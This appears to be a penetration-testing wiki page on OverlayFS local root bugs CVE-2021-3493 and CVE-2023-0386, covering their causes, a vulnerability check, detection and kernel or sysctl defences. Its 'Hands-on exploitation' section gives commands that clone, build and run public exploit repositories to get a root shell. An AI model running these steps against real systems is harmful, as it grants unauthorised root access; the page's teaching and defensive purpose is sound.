# OverlayFS Privilege Escalation

**OverlayFS has produced a series of local-root vulnerabilities because it lets unprivileged users create mounts (via user namespaces) and mishandles file capabilities and ownership across its layers.** OverlayFS is the union filesystem behind Docker and modern distro layering; when a kernel ships an OverlayFS that trusts attacker-controlled metadata, a low-privileged user can craft a file that gains file capabilities or SUID-root ownership on the host. The two most weaponised are CVE-2021-3493 (Ubuntu) and CVE-2023-0386.

## The two main bugs

- **CVE-2021-3493 (Ubuntu-specific):** OverlayFS did not correctly drop file capabilities when copying a file up between layers, so a user could set an `xattr` granting `cap_setuid` (etc.) that was then honoured on the underlying host filesystem — instant root. Affected Ubuntu kernels through 2021.
- **CVE-2023-0386:** improper ownership handling when copying a **SUID** file from a lower to an upper layer let an unprivileged user (in a user namespace) end up with a **SUID-root binary** they control on the host. Affected Linux 5.11–6.2 with unprivileged user namespaces enabled.

Both depend on **unprivileged user namespaces** being permitted (`kernel.unprivileged_userns_clone=1`, common on Ubuntu).

## Detect a vulnerable target

```bash
uname -r
cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null   # 1 = user namespaces allowed
sysctl kernel.unprivileged_userns_clone 2>/dev/null
```

## Hands-on exploitation

**CVE-2021-3493 (Ubuntu):**

```bash
# untested
git clone https://github.com/briskets/CVE-2021-3493.git
cd CVE-2021-3493
gcc exploit.c -o exploit
./exploit          # -> root shell
```

**CVE-2023-0386:**

```bash
# untested
git clone https://github.com/xkaneiki/CVE-2023-0386.git
cd CVE-2023-0386
make all
./fuse ./ovlcap/lower ./gc &   # terminal 1
./exp                           # terminal 2 -> root shell
id                              # uid=0(root)
```

## Detection and defenses

- **Detection:** unexpected OverlayFS mounts by non-root users, new SUID/capability files appearing on host filesystems, user-namespace creation events (auditd).
- **Defenses:** **patch the kernel**; disable unprivileged user namespaces where not required (`sysctl -w kernel.unprivileged_userns_clone=0`, or `user.max_user_namespaces=0`).

## Related
- [Linux Privilege Escalation](README.md) — module MOC
- [DirtyPipe CVE 2022 0847](DirtyPipe-CVE-2022-0847.md) — another modern kernel LPE
- [Namespace and Unshare Escape](Namespace-and-Unshare-Escape.md) — the user-namespace primitive these rely on
- [Container and Docker Escape](Container-and-Docker-Escape.md) — OverlayFS is the container layering filesystem
- [Linux Capabilities](Linux-Capabilities.md) — the capabilities CVE-2021-3493 forges
